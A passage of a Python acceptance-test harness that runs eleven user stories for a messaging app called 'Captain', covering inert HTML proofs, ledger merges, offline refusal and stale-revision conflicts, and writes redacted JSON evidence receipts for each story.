    typed = served.headers.get("content-type", "").startswith("text/html")
    run.check("html_typed_with_nosniff", typed and served.headers.get("x-content-type-options") == "nosniff")
    note: Op = {"op": "seat_reply", "actor": SEAT_A, "seat": SEAT_A, "client_id": "story11-proof", "answers": []}
    attached = run.do({**note, "text": "Proof attached.", "attachments": [sha]})
    run.check("proof_attached_to_thread", attached.accepted, attached)
    frame = run.do(ui("open_proof", "laptop", seat=SEAT_A, sha256=sha, viewport=VIEWPORTS["laptop"]))
    attributes = vc.as_dict(frame.body.get("iframe"))
    bare = (attributes.get("sandbox"), attributes.get("referrerpolicy")) == ("", "no-referrer")
    run.check("iframe_sandbox_empty_no_referrer", bare, attributes)
    shell_csp = vc.as_str(frame.body.get("shell_csp"))
    run.check("app_shell_frames_only_self", vc.frame_sources(shell_csp) == ["'self'"], shell_csp)
    still = (frame.body.get("scripts"), frame.body.get("frame_requests")) == (0, 0)
    run.check("scripts_do_not_run_or_call_out", still, frame.body)
    run.check("effect_buttons_outside_frame", frame.body.get("effect_buttons_in_frame") == 0, frame.body)
    download = run.do(ui("verify_download", "laptop", sha256=sha))
    matched = download.body.get("matches") is True and download.body.get("digest") == sha
    run.check("web_crypto_digest_matches_download", matched, download.body)
    blob = run.do(captain("media_get", sha256="$absent:proof"))
    run.check("unknown_blob_refused", blob.status == 404, blob.status)
    span = run.do(captain("media_get", sha256="$absent:proof", range=[0, 15]))
    run.check("unknown_range_refused", span.status == 404, span.status)
    seat = run.do({"op": "media_probe", "actor": SEAT_C, "sha256": sha})
    run.check("ungranted_seat_probe_404", seat.status == 404, seat.status)
    part = run.do(captain("media_get", sha256=sha, range=[0, 15]))
    ranged = part.status == 206 and part.headers.get("content-range", "").startswith("bytes 0-15/")
    run.check("granted_range_206", ranged and part.body.get("bytes") == 16, part.headers)
    absent = run.do({"op": "media_probe", "actor": SEAT_C, "sha256": "$absent:proof"})
    same = (absent.status, absent.code) == (seat.status, seat.code)
    run.check("seat_probe_gives_no_existence_oracle", same, absent)


STORIES: tuple[Story, ...] = (
    Story(
        1,
        "Phone decision (390x844) while laptop sleeps",
        "phone-decision",
        (
            "laptop_ledger_reported_offline",
            "devbox_ledger_current",
            "phone_single_column_no_overflow",
            "phone_touch_targets_44px",
            "phone_composer_17px",
            "two_way_decision_applied_in_one_tap",
            "docket_left_queue",
            "decision_recorded_by_signed_uplink",
            "sleeping_laptop_fleet_untouched",
        ),
        phone_decision,
    ),
    Story(
        2,
        "Quote-reply with an image",
        "quote-reply-image",
        (
            "quote_reply_accepted",
            "reply_quotes_exact_original",
            "reply_carries_image_attachment",
            "image_served_as_png_nosniff",
            "image_bytes_match_digest",
            "thread_renders_quote_and_inline_image",
            "quote_reply_clears_owed",
            "ungranted_attachment_refused",
            "unknown_quote_refused",
            "made_up_quote_never_shown",
        ),
        quote_reply_with_image,
    ),
    Story(
        3,
        "Forward a proof to another seat",
        "forward-proof",
        (
            "proof_fetched_to_home",
            "destination_blocked_before_forward",
            "proof_shared_with_commander",
            "forward_accepted",
            "provenance_names_origin",
            "provenance_is_server_derived",
            "destination_seat_receives_forward",
            "destination_realm_granted",
            "unrelated_realm_still_refused",
            "provenance_immutable_on_retry",
            "client_written_provenance_refused",
            "seat_cannot_forge_forward",
            "other_seat_file_not_attached",
        ),
        forward_proof,
    ),
    Story(
        4,
        "Multi-select and copy",
        "multi-select-copy",
        (
            "selection_count_reported",
            "copies_selected_messages_in_thread_order",
            "copy_excludes_unselected",
            "copy_changes_no_receipts",
            "unknown_selection_refused",
        ),
        multi_select_copy,
    ),
    Story(
        5,
        "Recovery after waiter death",
        "waiter-recovery",
        (
            "no_false_delivery_while_waiter_dead",
            "waiter_down_alert_with_recovery_command",
            "not_delivered_alert_after_60s",
            "recovery_command_copied_from_waiter_down_banner",
            "copy_confirmed_on_the_button",
            "rearm_restores_single_holder",
            "wake_is_count_only",
            "message_delivered_after_recovery",
            "message_read_after_recovery",
            "nothing_lost_nothing_duplicated",
            "alerts_clear_after_recovery",
            "second_waiter_refused",
        ),
        waiter_recovery,
    ),
    Story(
        6,
        "Offline refusal",
        "offline-refusal",
        (
            "choice_arms_primary_while_online",
            "all_hold_actions_disabled",
            "offline_copy_names_machine_and_no_approval",
            "draft_preserved_offline",
            "disabled_choice_refuses_click",
            "offline_primary_tap_refused",
            "server_refuses_ledger_not_current",
            "rank_edit_refused_offline",
            "no_approval_banked",
            "chat_stays_usable",
            "nothing_applied_after_reconnect",
            "draft_survives_reconnect",
        ),
        offline_refusal,
    ),
    Story(
        7,
        "Cross-machine ledger merge",
        "ledger-merge",
        (
            "both_machines_listed_with_ledgers",
            "global_card_ids_namespaced",
            "same_raw_card_id_no_collision",
            "combined_queue_sorted_by_tuple",
            "owner_snapshot_accepted",
            "stale_ledger_reported_per_ledger",
            "offline_ledger_does_not_block_sibling",
            "actionable_count_only_from_current_ledgers",
            "non_current_ledger_refuses_writes",
            "current_sibling_accepts_writes",
            "second_claim_flagged_claimed_twice",
            "claimed_twice_never_clears_on_timeout",
            "claim_conflict_isolated_to_one_ledger",
        ),
        ledger_merge,
    ),
    Story(
        8,
        "Theme choice kept across sessions and devices",
        "theme-choice",
        (
            "theme_toggle_only_in_settings",
            "dark_choice_saved",
            "theme_follows_to_second_device",
            "theme_kept_across_sessions",
            "second_device_renders_saved_theme",
            "unknown_theme_refused",
            "only_captain_changes_theme",
            "light_choice_round_trips",
        ),
        theme_choice,
    ),
    Story(
        9,
        "Two-tap one_way stale-revision conflict",
        "stale-two-tap",
        (
            "viewed_revision_shows_no_bars",
            "tap_one_arms_with_effect_warning",
            "tap_one_sends_nothing",
            "tap_two_gets_409_hold_superseded",
            "conflict_names_current_rev",
            "changed_bullets_show_2px_bars",
            "tap_one_disarmed",
            "choice_cleared",
            "draft_preserved_on_conflict",
            "nothing_applied_on_conflict",
            "new_rev_requires_fresh_two_taps",
            "arming_lapses_after_5s",
            "fresh_two_taps_apply_through_signed_channel",
        ),
        stale_two_tap,
    ),
    Story(
        10,
        "Mid-draft human typing under inbox flood",
        "draft-under-flood",
        (
            "turn_held_while_human_drafts",
            "wake_line_count_only",
            "draft_bytes_identical_under_flood",
            "flood_delivered_not_read",
            "zero_spliced_chars",
            "zero_pty_typing",
            "every_message_offered_once",
            "receipts_reach_read",
            "receipts_never_regress",
            "read_does_not_clear_owed",
            "unnamed_reply_does_not_clear_owed",
            "ambiguous_auto_answer_clears_nothing",
            "answering_reply_clears_only_named_id",
        ),
        draft_under_flood,
    ),
    Story(
        11,
        "Inert scripts-off HTML proof and SHA-256 verified download",
        "inert-proof",
        (
            "html_served_with_inert_csp",
            "csp_names_script_src_none_and_sandbox",
            "html_typed_with_nosniff",
            "proof_attached_to_thread",
            "iframe_sandbox_empty_no_referrer",
            "app_shell_frames_only_self",
            "scripts_do_not_run_or_call_out",
            "effect_buttons_outside_frame",
            "web_crypto_digest_matches_download",
            "unknown_blob_refused",
            "unknown_range_refused",
            "ungranted_seat_probe_404",
            "granted_range_206",
            "seat_probe_gives_no_existence_oracle",
        ),
        inert_proof,
    ),
)


def story_status(run: StoryRun, story: Story, error: str) -> tuple[str, list[str], list[str]]:
    recorded = {check.name for check in run.checks}
    failed = [check.name for check in run.checks if not check.ok]
    missing = [name for name in story.required if name not in recorded]
    if error or run.session.findings:
        return "fail", failed, missing
    if run.session.unsupported:
        return "blocked", failed, missing
    return ("fail" if failed or missing else "pass"), failed, missing


def write_evidence(path: pathlib.Path, run: StoryRun, receipt: dict[str, JSON], error: str) -> None:
    document: dict[str, JSON] = {
        "receipt": receipt,
        "error": error,
        "checks": [{"name": check.name, "ok": check.ok, "detail": check.detail} for check in run.checks],
        "findings": [finding.to_json() for finding in run.session.findings],
        "steps": [{"op": step.op, "reply": step.reply.to_json()} for step in run.session.steps],
    }
    text = json.dumps(document, indent=2, sort_keys=True)
    for secret in sorted(run.session.shadow.secrets):
        text = text.replace(secret, "[redacted]")
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text + "\n", encoding="utf-8")


def run_story(story: Story, target: SystemUnderTest, mode: str, evidence_dir: pathlib.Path) -> dict[str, JSON]:
    started = time.monotonic()
    run = StoryRun(Session(target))
    error = ""
    try:
        story.play(run)
    except vc.CRASH_TYPES as crash:
        error = f"{type(crash).__name__}: {crash}"
    status, failed, missing = story_status(run, story, error)
    evidence = evidence_dir / f"story-{story.story_id:02d}-{story.slug}.json"
    receipt: dict[str, JSON] = {
        "story_id": story.story_id,
        "name": story.name,
        "status": status,
        "checks_passed": sum(1 for check in run.checks if check.ok),
        "checks_total": len(story.required),
        "failed_checks": vc.jlist(failed),
        "missing_checks": vc.jlist(missing),
        "invariant_findings": vc.jlist(sorted({finding.signature for finding in run.session.findings})),
        "unsupported_ops": run.session.unsupported,
        "evidence_paths": [str(evidence)],
        "elapsed_ms": int((time.monotonic() - started) * 1000),
        "mode": mode,
        "target": target.name,
    }
    write_evidence(evidence, run, receipt, error)
    return receipt


def run_stories(
    target: SystemUnderTest, mode: str, evidence_dir: pathlib.Path, wanted: Sequence[int] = ()
) -> list[dict[str, JSON]]:
    chosen = [story for story in STORIES if not wanted or story.story_id in wanted]
    return [run_story(story, target, mode, evidence_dir) for story in chosen]


def build_target(args: argparse.Namespace) -> SystemUnderTest:
    if args.real:
        return RealTarget(args.mode, args.browser or "", patient=True)
    browser = browser_command(args.browser) if args.browser else ()
    if args.config is not None:
        loaded: JSON = json.loads(args.config.read_text(encoding="utf-8"))
        config = config_from_json(loaded, args.config.resolve().parent)
        if browser:
            config = WireConfig(**{**config.__dict__, "browser_command": browser})
        return WireTarget(config)
    if args.base_url is None:
        return ReferenceTarget(mode=args.mode)
    credentials: dict[str, dict[str, str]] = {}
    if args.credentials_file is not None:
        listed: JSON = json.loads(args.credentials_file.read_text(encoding="utf-8"))
        credentials = {
            actor: {k: v for k, v in vc.as_dict(secret).items() if isinstance(v, str)}
            for actor, secret in vc.as_dict(listed).items()
        }
    return WireTarget(
        WireConfig(
            args.base_url.rstrip("/"),
            f"{args.mode}:{args.base_url}",
            credentials,
            args.socket or "",
            args.unix_peer or "",
            tuple(args.qd.split()) if args.qd else (),
            browser_command=browser,
        )
    )


def parse(argv: Sequence[str] | None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Run the 11 Captain user stories and print one receipt per story.")
    parser.add_argument("--mode", choices=MODES, default="local")
    parser.add_argument("--base-url", help="origin of qd-local, staging or production; omit for the reference contract")
    parser.add_argument("--config", type=pathlib.Path, help="a v2-wire-config/1 file; replaces --base-url")
    parser.add_argument("--credentials-file", type=pathlib.Path, help="actor credentials, mode 0600, outside the repo")
    parser.add_argument("--socket", help="path of the fleet writer socket")
    parser.add_argument("--unix-peer", help="the peer class the fleet writer socket gives this process")
    parser.add_argument("--qd", help="the qd command line, for example 'qd'")
    parser.add_argument("--browser", choices=BROWSERS, help="drive the screens with Playwright in this browser")
    parser.add_argument("--real", action="store_true", help="launch the real stack of --mode from this checkout")
    parser.add_argument("--evidence-dir", type=pathlib.Path)
    parser.add_argument("--story", type=int, action="append", default=[], choices=[story.story_id for story in STORIES])
    args = parser.parse_args(argv)
    if args.mode == "hosted" and args.base_url is None and args.config is None and not args.real:
        parser.error("--mode hosted needs --base-url or --config")
    return args


def main(argv: Sequence[str] | None = None) -> int:
    args = parse(argv)
    evidence_dir = args.evidence_dir or pathlib.Path(tempfile.mkdtemp(prefix="v2-story-evidence-"))
    target = build_target(args)
    try:
        receipts = run_stories(target, args.mode, evidence_dir, args.story)
    finally:
        target.close()
    sys.stdout.write(json.dumps(receipts, indent=2) + "\n")
    return 0 if all(receipt.get("status") == "pass" for receipt in receipts) else 1


if __name__ == "__main__":
    sys.exit(main())
